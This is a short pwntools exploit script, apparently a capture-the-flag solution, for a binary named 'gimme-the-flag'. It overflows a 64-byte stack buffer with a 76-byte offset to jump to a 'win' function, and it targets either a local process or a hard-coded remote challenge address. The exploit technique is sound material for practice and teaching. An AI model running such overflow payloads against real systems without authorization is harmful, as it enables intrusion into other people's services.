#!/usr/bin/env python3
from pwn import *

exe = ELF("./gimme-the-flag")
context.binary = exe

# Usage examples:
#   ./exploit.py                → remote (default)
#   ./exploit.py LOCAL          → local process
#   ./exploit.py LOCAL GDB      → local + gdb attach


def conn():
    if args.LOCAL:
        r = process([exe.path])
        if args.GDB:
            gdb.attach(r, gdbscript=gdbscript)
    else:
        r = remote("194.164.148.36", 13371)
    return r


gdbscript = """
# Examples:
# b *main
# b *main+0x123
# ni
# c
continue
""".strip()

# Shortcuts (after io = conn())
s = lambda x: io.send(x)  # send raw bytes
sl = lambda x: io.sendline(x)  # send + \n
sa = lambda x, y: io.sendafter(x, y)  # wait for x → send y
sla = lambda x, y: io.sendlineafter(x, y)  # wait for x → sendline y
ru = lambda x: io.recvuntil(x)  # recv until x (include x)
rv = lambda n: io.recv(n)  # recv exactly n bytes
rl = lambda: io.recvline()  # recv until \n
ra = lambda: io.recvall()  # recv everything left

io = None


def main():
    global io
    io = conn()

    # ────── exploit starts here ──────
    # vuln(): char name[64]; fgets(name, 200, stdin); no canary check.
    # offset name -> saved return address = 76 (confirmed via cyclic/coredump)
    offset = 76
    payload = flat(
        b"A" * offset,
        exe.symbols["win"],
    )
    sla(b":", payload)

    io.interactive()


if __name__ == "__main__":
    main()